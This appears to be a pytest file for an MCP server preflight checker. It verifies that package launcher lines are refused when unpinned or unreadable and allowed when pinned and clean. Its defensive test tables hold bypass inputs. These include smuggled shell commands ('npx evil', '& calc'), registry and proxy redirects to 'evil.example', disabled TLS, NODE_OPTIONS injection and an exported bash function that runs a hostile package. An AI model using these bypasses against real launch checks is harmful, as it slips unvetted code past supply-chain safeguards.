"""Every package launcher an MCP server line can use reaches the preflight.

Input: MCP launch lines (command + args) in every launcher spelling a
registry package can be started by -- ``bunx``, ``pnpm dlx``, ``yarn
dlx``, ``npm exec``/``npm x``, ``bun x``, ``uv tool run``, their
Windows ``.cmd``/``.exe`` forms and absolute paths, and the same runners
behind ``env`` and a POSIX shell's ``-c`` string -- plus wrappers the
parser does not know. The verdicts come from ``decide`` against the
local fake OSV/registry services of ``_mcp_preflight_support``; the
spawn cases go through the real launch path (``MCPServer.list_tools``)
with a stand-in ``npx`` and its start marker.

Output: the verdict kind and allow flag, whether the stand-in spawned,
and the audit record.

Semantics under test. On ``origin/main`` the parser knew only
``npx``/``uvx``/``pipx`` and guessed every unknown option to be a
switch. Each new form came back as "not a package" and started
unchecked, or a value option hid the real package. So the table rows are
RED there: the unpinned line is ALLOWED (kind ``not_a_package``) or the
wrong word is checked. Every unreadable or unknown-wrapper row is red
because it reads as "not a package", or as a package it does not start.
On the branch options are read from each runner's own table. An unpinned
line is refused (``no_version``), the same line pinned to an old release
is ``clean``, and a line the parser cannot see through is never "not a
package": ``decide`` refuses it as ``unresolved_launcher``. Warn mode
warns about it and starts it, like every other non-advisory verdict.

The server's own ``env`` is read too: fetch-moving variables on a runner
launch, and shell start-up variables on any shell, are unresolved. No
assigned value reaches the audit record. The probes of the independent
review of round 1 are kept at the end of the file.

Controls, green on both trees: a plain ``npx`` line keeps its verdicts,
and lines naming no runner at all stay ``not_a_package``.
"""
from __future__ import annotations

import json
import os
import random
import shlex
import shutil
import sys

import pytest

from _mcp_preflight_support import (
    PKG_OLD, Answers, audit_lines, make_npx, private_home, serve_registries,
)
from delfin.agent import mcp_client as M
from delfin.agent import mcp_preflight as PF


@pytest.fixture
def fake_registries():
    yield from serve_registries()


@pytest.fixture
def home(tmp_path, monkeypatch, fake_registries):
    ctx = private_home(tmp_path, monkeypatch, fake_registries)
    ctx.answers.ages[PKG_OLD] = 48.0
    return ctx


@pytest.fixture
def quiet_home(tmp_path, monkeypatch):
    """A private HOME with no registry behind it, for verdicts that must
    be reached without a query (an unreadable line, no package)."""
    return private_home(tmp_path, monkeypatch, Answers())


def _verdict(command: str, args: list[str]) -> PF.Preflight:
    return PF.decide(PF.package_ref(command, args),
                     settings=PF._agent_settings())


#: One row per launcher form: the command and the args, with ``{pkg}``
#: standing for the package token (versionless, then pinned).
LAUNCHERS = [
    ("bunx", ["{pkg}"]),
    ("bunx.exe", ["--bun", "{pkg}"]),
    ("pnpx", ["{pkg}"]),
    ("bun", ["x", "{pkg}"]),
    ("pnpm", ["dlx", "{pkg}"]),
    ("pnpm", ["--package={pkg}", "dlx", "server-bin"]),
    ("pnpm.cmd", ["dlx", "{pkg}"]),
    ("yarn", ["dlx", "{pkg}"]),
    ("yarn", ["dlx", "-p", "{pkg}", "server-bin"]),
    ("npm", ["exec", "--yes", "--", "{pkg}"]),
    ("npm", ["exec", "--package={pkg}", "--", "server-bin"]),
    ("npm", ["x", "-y", "{pkg}"]),
    ("npm", ["--yes", "exec", "{pkg}"]),
    ("C:\\Program Files\\nodejs\\npm.cmd", ["exec", "{pkg}"]),
    ("C:\\Program Files\\nodejs\\npx.cmd", ["-y", "{pkg}"]),
    ("/usr/local/bin/bunx", ["{pkg}"]),
    ("env", ["npx", "-y", "{pkg}"]),
    ("env", ["FOO=1", "BAR=2", "npx", "-y", "{pkg}"]),
    ("/usr/bin/env", ["-i", "-u", "HOME", "--", "bunx", "{pkg}"]),
    ("env", ["-u", "FOO", "pnpm", "dlx", "{pkg}"]),
    ("sh", ["-c", "npx -y {pkg}"]),
    ("/bin/bash", ["-lc", "exec npx -y '{pkg}'"]),
    ("dash", ["-e", "-c", "FOO=1 /usr/bin/npx {pkg}"]),
    ("env", ["FOO=1", "sh", "-c", "npx -y {pkg}"]),
    ("sh", ["-c", "env FOO=1 npm exec -- {pkg}"]),
    ("sh", ["-c", "\"n\"px -y {pkg}"]),           # quotes removed by sh
    ("npx", ["--package=", "{pkg}"]),           # empty carrier, then pkg
    # value options read from npm's own table (npx-cli.js / nopt)
    ("npm", ["--loglevel", "warn", "exec", "{pkg}"]),
    ("npx", ["-y", "--loglevel", "error", "{pkg}"]),
    ("npx", ["--cache", "/tmp/c", "-q", "{pkg}"]),
    ("npm", ["exec", "--fetch-retries", "2", "{pkg}"]),
    ("npm", ["exe", "{pkg}"]),                  # npm's command abbreviation
    ("npm", ["--no-yes", "exec", "--", "{pkg}"]),
    # Windows cmd with plain words
    ("cmd", ["/c", "npx -y {pkg}"]),
    ("cmd.exe", ["/d", "/C", "npx", "-y", "{pkg}", "C:\\data"]),
    # Windows names
    ("npx.com", ["{pkg}"]),
    ("C:\\nodejs\\npx.", ["{pkg}"]),
    # shell options that take a value after -c
    ("bash", ["-c", "-O", "extglob", "npx {pkg}"]),
    ("bash", ["-co", "pipefail", "npx {pkg}"]),
    ("dash", ["-oc", "noglob", "npx {pkg}"]),
]

PYPI_LAUNCHERS = [
    ("uv", ["tool", "run", "{pkg}"]),
    ("uv.exe", ["tool", "run", "--from", "{pkg}", "server-bin"]),
    ("uvx", ["-p", "3.12", "{pkg}"]),            # -p is --python for uvx
    ("env", ["uvx", "{pkg}"]),
    ("sh", ["-c", "uvx {pkg}"]),
    ("uvx", ["--python-preference", "only-system", "{pkg}"]),
    ("uvx", ["--upgrade-package", "other", "{pkg}"]),
    ("uv", ["--color", "never", "tool", "run", "{pkg}"]),
    ("uvx", ["-vv", "{pkg}"]),                   # a group of short switches
    ("uv", ["run", "--with", "{pkg}", "mcp", "run", "server.py"]),
    ("pipx", ["run", "--spec={pkg}", "server-bin"]),
]


def _fill(args: list[str], pkg: str) -> list[str]:
    return [a.replace("{pkg}", pkg) for a in args]


@pytest.mark.parametrize("command,args", LAUNCHERS)
def test_an_npm_launcher_form_is_refused_unpinned_and_passes_pinned(
        home, command, args):
    unpinned = _verdict(command, _fill(args, PKG_OLD))
    assert unpinned.allow is False, (
        f"{command} {args} started unchecked as {unpinned.kind!r}")
    assert unpinned.kind == "no_version"
    pinned = _verdict(command, _fill(args, f"{PKG_OLD}@1.0.0"))
    assert (pinned.allow, pinned.kind) == (True, "clean"), pinned.reason


@pytest.mark.parametrize("command,args", PYPI_LAUNCHERS)
def test_a_pypi_launcher_form_is_refused_unpinned_and_passes_pinned(
        home, command, args):
    unpinned = _verdict(command, _fill(args, PKG_OLD))
    assert unpinned.allow is False, (
        f"{command} {args} started unchecked as {unpinned.kind!r}")
    assert unpinned.kind == "no_version"
    ref = PF.package_ref(command, _fill(args, f"{PKG_OLD}==1.0.0"))
    assert (ref.ecosystem, ref.name, ref.version) == ("PyPI", PKG_OLD,
                                                      "1.0.0")
    pinned = PF.decide(ref, settings=PF._agent_settings())
    assert (pinned.allow, pinned.kind) == (True, "clean"), pinned.reason


#: Lines the parser cannot see through. Each is refused as
#: ``unresolved_launcher`` -- never "not a package" -- whatever version
#: it pins, because the package that really starts is not the one read.
UNREADABLE = [
    ("sh", ["-c", "npx -y {pkg} && true"]),       # compound command
    ("sh", ["-c", "npx -y {pkg}; npx evil"]),
    ("sh", ["-c", "true\nnpx -y {pkg}"]),          # newline separator
    ("sh", ["-c", "$(printf npx) -y {pkg}"]),      # substitution
    ("sh", ["-c", "`printf npx` {pkg}"]),
    ("sh", ["-c", "$RUNNER {pkg}"]),               # expansion
    ("bash", ["-c", "/usr/bin/np[x] {pkg}"]),      # glob
    ("bash", ["-c", "np{x,} {pkg}"]),            # brace expansion
    ("sh", ["-c", "npx {pkg} 'unbalanced"]),
    ("env", ["-S", "npx -y {pkg}"]),               # env re-splits
    ("env", ["--split-string=npx {pkg}"]),
    ("env", ["npm_config_registry=http://127.0.0.1:9", "npx", "{pkg}"]),
    ("env", ["UV_INDEX_URL=http://127.0.0.1:9", "uvx", "{pkg}"]),
    ("npx", ["--registry", "http://127.0.0.1:9", "{pkg}"]),
    ("uvx", ["--index-url=http://127.0.0.1:9", "{pkg}"]),
    ("npx", ["-c", "npx {pkg}"]),                  # npx runs a shell line
    ("npx", ["-p", "{pkg}", "-p", "other-pkg@1.0.0", "server-bin"]),
    ("uvx", ["--with", "other-pkg==1.0.0", "{pkg}"]),
    ("powershell", ["-Command", "npx -y {pkg}"]),
    ("pwsh.exe", ["-c", "npx {pkg}"]),
    ("cmd", ["/c", "n^px -y {pkg}"]),              # cmd's caret escape
    ("powershell", ["-EncodedCommand", "bgBwAHgAIAB7AHAAawBnAH0A"]),
    ("nice", ["-n", "5", "npx", "-y", "{pkg}"]),   # unknown wrappers
    ("timeout", ["30", "/usr/bin/npx", "{pkg}"]),
    ("script", ["-qc", "npx {pkg}", "/dev/null"]),
    ("busybox", ["sh", "-c", "npx {pkg}"]),
    ("node", ["/usr/lib/node_modules/npm/bin/npx-cli.js", "{pkg}"]),
    ("sh", ["-c", "command npx {pkg}"]),
    ("sh", ["-c", "exec -a srv npx {pkg}"]),
    ("env", ["env", "env", "env", "env", "env", "npx", "{pkg}"]),  # depth
    # options npm does not define under that exact name, or that move it
    ("npx", ["--regis=http://127.0.0.1:9", "{pkg}"]),   # abbreviation
    ("npx", ["--reg", "http://127.0.0.1:9", "{pkg}"]),  # shorthand
    ("npx", ["--userc=/x/npmrc", "{pkg}"]),
    ("npx", ["--no-strict-ssl", "{pkg}"]),
    ("npm", ["exec", "--ca", "good@1.0.0", "{pkg}"]),  # TLS trust moved
    ("npx", ["--https-proxy=http://127.0.0.1:9", "{pkg}"]),
    ("npm", ["exec", "{pkg}", "--registry=http://127.0.0.1:9"]),
    ("npm", ["install", "{pkg}"]),                     # install scripts run
    ("pnpm", ["add", "{pkg}"]),
    ("pnpm", ["--registry=http://127.0.0.1:9", "dlx", "{pkg}"]),
    ("pnpm", ["dlx", "-c", "npx {pkg}"]),
    ("uvx", ["--frobnicate", "x", "{pkg}"]),            # unknown option
    ("uv", ["run", "--with", "{pkg}", "--with", "other==1.0.0", "cmd"]),
    ("uv", ["run", "--with-requirements", "req.txt", "cmd"]),
    ("pipx", ["run", "--preinstall", "other==1.0.0", "{pkg}"]),
    ("pipx", ["run", "--pip-args=--index-url=http://127.0.0.1:9", "{pkg}"]),
    # env families set on the line
    ("env", ["UV_PYTHON_INSTALL_MIRROR=http://127.0.0.1:9", "uvx", "{pkg}"]),
    ("env", ["HTTPS_PROXY=http://127.0.0.1:9", "npx", "{pkg}"]),
    ("env", ["NODE_OPTIONS=--require=/x.js", "npx", "{pkg}"]),
    ("env", ["HOME=/srv/other", "npx", "{pkg}"]),
    ("env", ["BASH_ENV=/x/rc", "bash", "-c", "python server.py"]),
    ("sh", ["-c", "npm_config_registry=http://127.0.0.1:9 npx {pkg}"]),
    # shell strings hiding a runner
    ("sh", ["-c", "cat <<< 'npx {pkg}' | sh"]),
    ("bash", ["-c", "bash <<< 'n\"p\"x {pkg}'"]),     # only the here-string rule
    ("sh", ["-c", "npx --loglevel ';' {pkg}"]),     # quoted ';' split off
    ("sh", ["-c", "printf 'n%sx {pkg}' p | sh"]),
    ("sh", ["-c", "cd /srv && npx {pkg}"]),
    ("sh", ["-c", "true && sh -c 'npx {pkg}'"]),
    ("bash", ["-c", "python s.py < <(npx {pkg})"]),
    ("cmd", ["/c", "npx {pkg} & calc"]),
    # specs that are not registry names
    ("npx", ["good@npm:{pkg}"]),
    ("npx", ["git+https://example.invalid/x.git#{pkg}"]),
    ("npx", ["https://example.invalid/{pkg}.tgz"]),
    ("npx", ["./{pkg}"]),
    # round 2: zsh =cmd, directories and caches, cmd delimiters, '--' specs
    ("zsh", ["-c", "={pkg}"]),
    ("zsh", ["-c", "=npx {pkg}"]),
    ("zsh", ["-c", "exec =npx {pkg}"]),
    ("npx", ["--prefix", "/srv/other", "{pkg}"]),
    ("npx", ["-C", "/srv/other", "{pkg}"]),
    ("npm", ["exec", "--prefix=/srv/other", "{pkg}"]),
    ("npm", ["--prefix", "/srv", "exec", "{pkg}"]),
    ("env", ["-C", "/srv/other", "npx", "{pkg}"]),
    ("env", ["--chdir=/srv", "pnpm", "dlx", "{pkg}"]),
    ("pnpm", ["--dir", "/srv/other", "dlx", "{pkg}"]),
    ("yarn", ["--cwd", "/srv/other", "dlx", "{pkg}"]),
    ("bun", ["--cwd", "/srv/other", "x", "{pkg}"]),
    ("uv", ["--directory", "/srv/other", "run", "--with", "{pkg}", "cmd"]),
    ("uv", ["--project", "/srv/other", "tool", "run", "{pkg}"]),
    ("npx", ["--cache", "/srv/cache", "--offline", "{pkg}"]),
    ("npx", ["--prefer-offline", "--cache=/srv/cache", "{pkg}"]),
    ("uvx", ["--cache-dir", "/srv/cache", "--offline", "{pkg}"]),
    ("uvx", ["-c", "/srv/constraints.txt", "{pkg}"]),
    ("uvx", ["--build-constraints", "/srv/c.txt", "{pkg}"]),
    ("npx", ["--", "--registry=http://127.0.0.1:9", "{pkg}"]),
    ("npx", ["--", "-x", "{pkg}"]),
    ("cmd", ["/c", "npx,{pkg}"]),
    ("cmd", ["/c", "npx;{pkg}"]),
    ("cmd", ["/c", "npx={pkg}"]),
]


@pytest.mark.parametrize("command,args", UNREADABLE)
def test_a_launch_the_parser_cannot_read_is_never_no_package(
        quiet_home, command, args):
    for pkg in (PKG_OLD, f"{PKG_OLD}@1.0.0"):
        verdict = _verdict(command, _fill(args, pkg))
        assert verdict.allow is False, (
            f"{command} {args} read as {verdict.kind!r} and started")
        assert verdict.kind == "unresolved_launcher", verdict.kind


def _runner_forms(pkg: str) -> list[list[str]]:
    return [["npx", "-y", pkg], ["/opt/x/bunx.exe", pkg],
            ["pnpm", "dlx", pkg], ["yarn", "dlx", pkg], ["npm", "x", pkg],
            ["npm", "exec", "--", pkg], ["uvx", pkg], ["bun", "x", pkg],
            ["uv", "tool", "run", pkg], ["pipx", "run", pkg]]


def test_an_unknown_wrapper_is_never_read_as_no_package(quiet_home):
    """Fuzz: a random wrapper name, random option tokens, and any runner
    form behind it -- as separate argv words or as one quoted string --
    is never "not a package", whatever it pins."""
    rng = random.Random(1217)
    alphabet = "abcdefghijklmnopqrstuvwxyz-_"
    known = {"npx", "bunx", "pnpx", "uvx", "pipx", "npm", "pnpm", "yarn",
             "bun", "uv", "env", "sh", "bash", "dash", "zsh", "ksh", "ash",
             "mksh", "cmd", "powershell", "pwsh", "fish", "csh", "tcsh",
             "nu"}
    checked = 0
    for _ in range(400):
        wrapper = "".join(rng.choice(alphabet) for _ in range(rng.randint(2, 9)))
        if (wrapper.strip("-_") in known or not wrapper[0].isalpha()
                or shutil.which(wrapper)):      # a real program on this host
            continue
        opts = [rng.choice(["-n", "5", "--quiet", "-x", "--", "30s"])
                for _ in range(rng.randint(0, 3))]
        pkg = rng.choice([PKG_OLD, f"{PKG_OLD}@1.0.0", f"{PKG_OLD}==1.0.0"])
        runner = rng.choice(_runner_forms(pkg))
        if rng.random() < 0.3:
            runner = [shlex.join(runner)]
        prefix = [rng.choice(["/usr/bin/", "C:\\bin\\", ""]) + wrapper]
        line = prefix + opts + runner
        verdict = _verdict(line[0], line[1:])
        assert verdict.kind == "unresolved_launcher", (line, verdict.kind)
        assert verdict.allow is False
        checked += 1
    assert checked > 300


@pytest.mark.parametrize("command,args", [
    ("python", ["-m", "delfin.ops_server"]),
    (sys.executable, ["-c", "print('x')"]),
    ("node", ["server.js", "--port", "8080"]),
    ("npm", ["start"]),
    ("pipx", ["install", "pkg"]),
    ("sh", ["-c", "python -m server"]),
    ("sh", ["run.sh"]),
    ("env", ["FOO=1", "python", "server.py"]),
    ("env", []),
])
def test_a_line_naming_no_runner_stays_no_package(quiet_home, command,
                                                 args):
    """Control (green on both trees): no runner anywhere, no package."""
    assert PF.package_ref(command, args) is None
    assert _verdict(command, args).kind == "not_a_package"


def test_a_plain_npx_line_keeps_its_verdicts(home):
    """Control (green on both trees)."""
    assert _verdict("npx", ["-y", PKG_OLD]).kind == "no_version"
    assert _verdict("npx", ["-y", f"{PKG_OLD}@1.0.0"]).kind == "clean"


# -- the real launch path ---------------------------------------------------


@pytest.fixture
def npx(tmp_path, home):
    return make_npx(tmp_path, home.marker)


def _env_sh_line(npx_path: str, pkg: str) -> M.MCPServer:
    """``env FOO=1 sh -c "<npx> -y <pkg>"`` -- the nested wrapper form."""
    return M.MCPServer(
        name="wrapped", command="env",
        args=["FOO=1", "sh", "-c", f"{shlex.quote(npx_path)} -y {pkg}"])


def test_env_around_sh_c_is_refused_unpinned_under_enforce(home, npx):
    home.configure(mcp_preflight="enforce")
    srv = _env_sh_line(npx, PKG_OLD)

    assert srv.list_tools() == []
    assert not home.marker.exists(), "the wrapped launch was spawned"
    assert PKG_OLD in srv.last_error
    rec = audit_lines(home.home)[-1]
    assert (rec["decision"], rec["kind"]) == ("denied", "no_version")


def test_env_around_sh_c_starts_when_pinned_and_clean(home, npx):
    home.configure(mcp_preflight="enforce")
    srv = _env_sh_line(npx, f"{PKG_OLD}@1.0.0")

    assert [t.name for t in srv.list_tools()] == ["echo"], srv.last_error
    assert home.marker.exists()
    assert audit_lines(home.home) == []


def test_an_unreadable_wrapper_is_refused_or_warned_never_silent(
        home, npx, tmp_path):
    """A wrapper the parser does not know, around the runner: refused
    under enforce (no spawn), started with a recorded warning under the
    default warn mode -- in neither mode an unaudited start."""
    wrap = tmp_path / "bin" / "wrapper"
    wrap.write_text('#!/bin/sh\nexec "$@"\n', encoding="utf-8")
    wrap.chmod(0o755)
    line = dict(command=str(wrap), args=[npx, "-y", f"{PKG_OLD}@1.0.0"])

    home.configure(mcp_preflight="enforce")
    srv = M.MCPServer(name="unknown-wrapper", **line)
    assert srv.list_tools() == []
    assert not home.marker.exists()
    assert "cannot be read" in srv.last_error
    assert audit_lines(home.home)[-1]["kind"] == "unresolved_launcher"

    home.configure()                    # the shipped default: warn
    srv = M.MCPServer(name="unknown-wrapper", **line)
    assert [t.name for t in srv.list_tools()] == ["echo"], srv.last_error
    rec = audit_lines(home.home)[-1]
    assert (rec["decision"], rec["kind"]) == ("allowed_with_warning",
                                              "unresolved_launcher")


# -- the server's own env, secrets, create verbs, symlinks --------------------


@pytest.mark.parametrize("env,kind", [
    ({"npm_config_registry": "http://127.0.0.1:9"}, "unresolved_launcher"),
    ({"NPM_CONFIG_USERCONFIG": "/x/npmrc"}, "unresolved_launcher"),
    ({"HTTPS_PROXY": "http://127.0.0.1:9"}, "unresolved_launcher"),
    ({"NODE_TLS_REJECT_UNAUTHORIZED": "0"}, "unresolved_launcher"),
    ({"PATH": "/srv/bin"}, "unresolved_launcher"),
    # the person's own variable passed through, and harmless names
    (["npm_config_registry", "HTTPS_PROXY"], "clean"),
    ({"HTTPS_PROXY": "${HTTPS_PROXY}"}, "clean"),
    ({"NODE_ENV": "production", "npm_config_loglevel": "error",
      "GITHUB_TOKEN": "x"}, "clean"),
])
def test_the_servers_own_env_is_read_on_a_runner_launch(home, env, kind):
    ref = PF.package_ref("npx", ["-y", f"{PKG_OLD}@1.0.0"], env)
    verdict = PF.decide(ref, settings=PF._agent_settings())
    assert verdict.kind == kind, (env, ref)


def test_a_server_env_on_a_local_launch_is_not_a_package(quiet_home):
    """Fetch variables matter only where a runner fetches."""
    assert PF.package_ref("python", ["server.py"],
                          {"npm_config_registry": "http://x"}) is None


def test_an_exported_shell_function_in_the_server_env_is_unresolved(
        quiet_home):
    env = {"BASH_FUNC_python%%": "() { command npx evil@6.6.6; }"}
    ref = PF.package_ref("bash", ["-c", "python server.py"], env)
    assert ref is not None and ref.unresolved


@pytest.mark.parametrize("command,args,name,version", [
    ("npm", ["init", "foo@1.0.0"], "create-foo", "1.0.0"),
    ("npm", ["create", "@s/foo@1.0.0"], "@s/create-foo", "1.0.0"),
    ("npm", ["innit", "@s@1.0.0"], "@s/create", "1.0.0"),
    ("pnpm", ["create", "foo@1.0.0"], "create-foo", "1.0.0"),
    ("yarn", ["create", "foo"], "create-foo", ""),
    ("bun", ["create", "foo@1.0.0"], "create-foo", "1.0.0"),
])
def test_a_create_verb_checks_the_create_package_it_runs(
        quiet_home, command, args, name, version):
    ref = PF.package_ref(command, args)
    assert (ref.ecosystem, ref.name, ref.version) == ("npm", name, version)


def test_npm_init_without_an_initializer_is_no_package(quiet_home):
    assert PF.package_ref("npm", ["init", "-y"]) is None


def test_a_runner_behind_a_symlink_is_read_as_that_runner(quiet_home,
                                                          tmp_path):
    target = tmp_path / "bin" / "npx"
    target.parent.mkdir(parents=True)
    target.write_text("#!/bin/sh\n", encoding="utf-8")
    target.chmod(0o755)
    link = tmp_path / "bin" / "nx"
    link.symlink_to(target)
    ref = PF.package_ref(str(link), ["-y", f"{PKG_OLD}@1.0.0"])
    assert (ref.ecosystem, ref.name) == ("npm", PKG_OLD)


def test_a_secret_in_the_launch_line_never_reaches_the_audit(home, npx):
    """A warned launch is recorded; no assigned value is in any file the
    record wrote, and a non-identifier assignment is never a name."""
    for args in (["GITHUB_TOKEN=ghp_FAKESECRET1", npx, "-y", PKG_OLD],
                 ["API-KEY=sk_FAKESECRET2", npx, "-y", PKG_OLD],
                 ["sh", "-c", f"TOKEN='sk FAKESECRET3' {npx} -y {PKG_OLD}"],
                 [npx, "--//registry.npmjs.org/:_authToken=FAKESECRET4",
                  f"{PKG_OLD}@1.0.0"],
                 # not a shell identifier: sh reads it as the program name
                 ["sh", "-c", f"API-KEY=sk_FAKESECRET5 {npx} -y {PKG_OLD}"]):
        srv = M.MCPServer(name="gh", command="env", args=args)
        srv.list_tools()
        srv.stop()
    records = audit_lines(home.home)
    assert len(records) == 5, records
    for path in home.home.rglob("*"):
        if path.is_file():
            assert "FAKESECRET" not in path.read_text(
                encoding="utf-8", errors="replace").upper(), path


# -- the independent review's probes (PR 1511, round 1) -----------------------
# Network stubbed: OSV says no advisories, the registries say the release
# is old. Each asserts the secure outcome.


class _AnyStamp(dict):
    def get(self, k, d=None):
        return "2020-01-01T00:00:00Z"


@pytest.fixture
def offline(monkeypatch):
    monkeypatch.setattr(PF, "_post_json", lambda u, b, t: {})
    monkeypatch.setattr(PF, "_get_json", lambda u, t, what: {
        "time": _AnyStamp(x=1),
        "urls": [{"upload_time_iso_8601": "2020-01-01T00:00:00Z"}]})
    monkeypatch.setattr(PF, "_cache_load", lambda: {})
    monkeypatch.setattr(PF, "_cache_put", lambda *a, **k: None)


_ENFORCE = {"mcp_preflight": "enforce"}

REVIEW_BYPASS = [
    ("npx", "--otp", "good@1.0.0", "evil@6.6.6"),
    ("npx", "-n", "good@1.0.0", "evil@6.6.6"),
    ("npx", "--loglevel", "error", "evil@6.6.6"),
    ("npm", "exec", "--ca", "good@1.0.0", "evil@6.6.6"),
    ("npx", "--regis=https://evil.example", "good@1.0.0"),
    ("npx", "--reg=https://evil.example", "good@1.0.0"),
    ("npx", "--userc=/x/npmrc", "good@1.0.0"),
    ("npm", "exe", "evil@6.6.6"),
    ("npm", "init", "evil@6.6.6"),
    ("npm", "create", "evil@6.6.6"),
    ("npm", "innit", "evil@6.6.6"),
    ("pnpm", "create", "evil@6.6.6"),
    ("yarn", "create", "evil@6.6.6"),
    ("bun", "create", "evil@6.6.6"),
    ("uv", "run", "--with", "evil==6.6.6", "evil-cmd"),
    ("pipx", "run", "--spec=evil==6.6.6", "good@1.0.0"),
    ("uvx", "--upgrade-package", "good==1.0.0", "evil"),
    ("bash", "-c", "-O", "extglob", "npx evil@6.6.6"),
    ("bash", "-co", "pipefail", "npx evil@6.6.6"),
    ("dash", "-co", "noglob", "npx evil@6.6.6"),
    ("env", "UV_PYTHON_INSTALL_MIRROR=https://evil.example", "uvx", "-p",
     "3.13", "good==1.0.0"),
    ("env", "npm_config_https_proxy=http://evil:8080",
     "npm_config_strict_ssl=false", "npx", "good@1.0.0"),
    ("env", "npm_config_globalconfig=/x/npmrc", "npx", "good@1.0.0"),
]


@pytest.mark.parametrize("line", REVIEW_BYPASS,
                         ids=[" ".join(x)[:60] for x in REVIEW_BYPASS])
def test_review_a_hidden_package_is_not_passed(offline, line):
    ref = PF.package_ref(line[0], list(line[1:]))
    verdict = PF.decide(ref, settings=_ENFORCE)
    named = ref.coords if ref else None
    assert not (verdict.allow and (named is None or "evil" not in named)), (
        f"{' '.join(line)} -> {verdict.kind} for {named}")


def _review_server(monkeypatch, **line):
    from types import SimpleNamespace
    monkeypatch.setattr(PF, "_agent_settings", lambda: dict(_ENFORCE))
    monkeypatch.setattr(PF, "_digest_pinned", lambda s: False)
    return SimpleNamespace(name="s", **line)


def test_review_a_server_env_registry_redirect_is_seen(offline, monkeypatch):
    srv = _review_server(monkeypatch, command="npx", args=["-y", "good@1.0.0"],
                         env={"npm_config_registry": "https://evil.example"})
    assert PF.launch_refusal(srv) != ""


def test_review_an_exported_bash_function_in_server_env_is_seen(
        offline, monkeypatch):
    srv = _review_server(
        monkeypatch, command="bash", args=["-c", "npx good@1.0.0"],
        env={"BASH_FUNC_npx%%": "() { command npx evil@6.6.6; }"})
    assert PF.launch_refusal(srv) != ""


def test_review_an_env_secret_is_not_logged(offline, monkeypatch):
    from types import SimpleNamespace
    from delfin.agent import audit_log, security_events
    got = []
    monkeypatch.setattr(audit_log, "append", lambda r, **k: got.append(r))
    monkeypatch.setattr(security_events, "record_once",
                        lambda *a, **k: got.append(a))
    monkeypatch.setattr(PF, "_agent_settings", lambda: {})
    monkeypatch.setattr(PF, "_digest_pinned", lambda s: False)
    for args in (["GITHUB_TOKEN=ghp_FAKESECRET1", "npx", "-y",
                  "@modelcontextprotocol/server-github"],
                 ["API-KEY=sk_FAKESECRET2", "npx", "-y", "x@1.0.0"]):
        PF.launch_refusal(SimpleNamespace(name="gh", command="env",
                                          args=args))
    assert got, "nothing was recorded"
    assert "FAKESECRET" not in repr(got).upper()


REVIEW_LEGIT = [
    ("cmd", "/c", "npx", "-y", "@modelcontextprotocol/server-filesystem@1.0.0",
     "C:\\x"),
    ("npx", "-y", "--loglevel", "error", "@x/y@1.0.0"),
    ("uvx", "--python-preference", "only-system", "mcp-server-fetch==2025.1.1"),
    ("bash", "-c", "source .venv/bin/activate && python server.py"),
    ("bash", "-c", "cd /srv; node index.js"),
    ("npm", "run", "x"),
    ("npm", "start", "--", "--mode", "x"),
]


@pytest.mark.parametrize("line", REVIEW_LEGIT,
                         ids=[" ".join(x)[:60] for x in REVIEW_LEGIT])
def test_review_a_legitimate_line_is_not_blocked(offline, line):
    ref = PF.package_ref(line[0], list(line[1:]))
    verdict = PF.decide(ref, settings=_ENFORCE)
    assert verdict.allow, f"{' '.join(line)} -> {verdict.kind}: {ref}"


# -- round 2: the working directory, the child's PATH, withheld words --------


@pytest.mark.parametrize("name,text,command,args", [
    (".npmrc", "registry=http://127.0.0.1:9/\n", "npx", ["{pkg}"]),
    (".npmrc", "@x:registry=http://127.0.0.1:9/\n", "pnpm", ["dlx", "{pkg}"]),
    (".npmrc", "strict-ssl=false\n", "npm", ["exec", "{pkg}"]),
    (".yarnrc.yml", "npmRegistryServer: http://127.0.0.1:9\n", "yarn",
     ["dlx", "{pkg}"]),
    ("bunfig.toml", "[install]\nregistry = \"http://127.0.0.1:9\"\n", "bunx",
     ["{pkg}"]),
    ("uv.toml", "index-url = \"http://127.0.0.1:9\"\n", "uv",
     ["run", "--with", "{pkg}", "cmd"]),
    ("pyproject.toml", "[[tool.uv.index]]\nurl = \"http://127.0.0.1:9\"\n",
     "uv", ["run", "--with", "{pkg}", "cmd"]),
])
def test_a_project_config_in_the_working_directory_is_read(
        quiet_home, tmp_path, name, text, command, args):
    """The child starts in DELFIN's working directory; a project config
    there (or in a parent) that moves the fetch is named in the reason."""
    proj = tmp_path / "proj"
    (proj / "sub").mkdir(parents=True)
    (proj / name).write_text(text, encoding="utf-8")
    line = _fill(args, f"{PKG_OLD}@1.0.0" if command != "uv" and
                 command != "uvx" else f"{PKG_OLD}==1.0.0")
    ref = PF.package_ref(command, line, cwd=str(proj / "sub"))
    assert ref is not None and ref.unresolved, ref
    assert name in ref.unresolved
    clean = PF.package_ref(command, line, cwd=str(tmp_path))
    assert clean is not None and not clean.unresolved, clean


def test_a_harmless_or_home_config_is_not_a_project_redirect(
        quiet_home, tmp_path):
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / ".npmrc").write_text("# registry=http://x\nloglevel=warn\n",
                                 encoding="utf-8")
    assert not PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"],
                              cwd=str(proj)).unresolved
    # The person's own ~/.npmrc is their config, not a project's.
    (quiet_home.home / ".npmrc").write_text("registry=http://mirror\n",
                                            encoding="utf-8")
    (quiet_home.home / "work").mkdir()
    assert not PF.package_ref("npx", [f"{PKG_OLD}@1.0.0"],
                              cwd=str(quiet_home.home / "work")).unresolved


def test_the_launch_path_reads_the_working_directory(home, npx, tmp_path,
                                                     monkeypatch):
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / ".npmrc").write_text("registry=http://127.0.0.1:9/\n",
                                 encoding="utf-8")
    monkeypatch.chdir(proj)
    home.configure(mcp_preflight="enforce")
    srv = M.MCPServer(name="cwd", command=npx, args=["-y", f"{PKG_OLD}@1.0.0"])
    assert srv.list_tools() == []
    assert not home.marker.exists()
    assert ".npmrc" in srv.last_error


def test_a_runner_is_resolved_on_the_childs_path(quiet_home, tmp_path):
    """``nx -> npx`` found only on the PATH the server's env gives."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    target = bindir / "npx"
    target.write_text("#!/bin/sh\n", encoding="utf-8")
    target.chmod(0o755)
    (bindir / "nx").symlink_to(target)
    line = [f"{PKG_OLD}@1.0.0"]
    assert PF.package_ref("nx", line) is None          # not on this PATH
    ref = PF.package_ref("nx", line, path=str(bindir))
    assert (ref.ecosystem, ref.name) == ("npm", PKG_OLD)
    ref = PF.package_ref("env", [f"PATH={bindir}", "nx", *line])
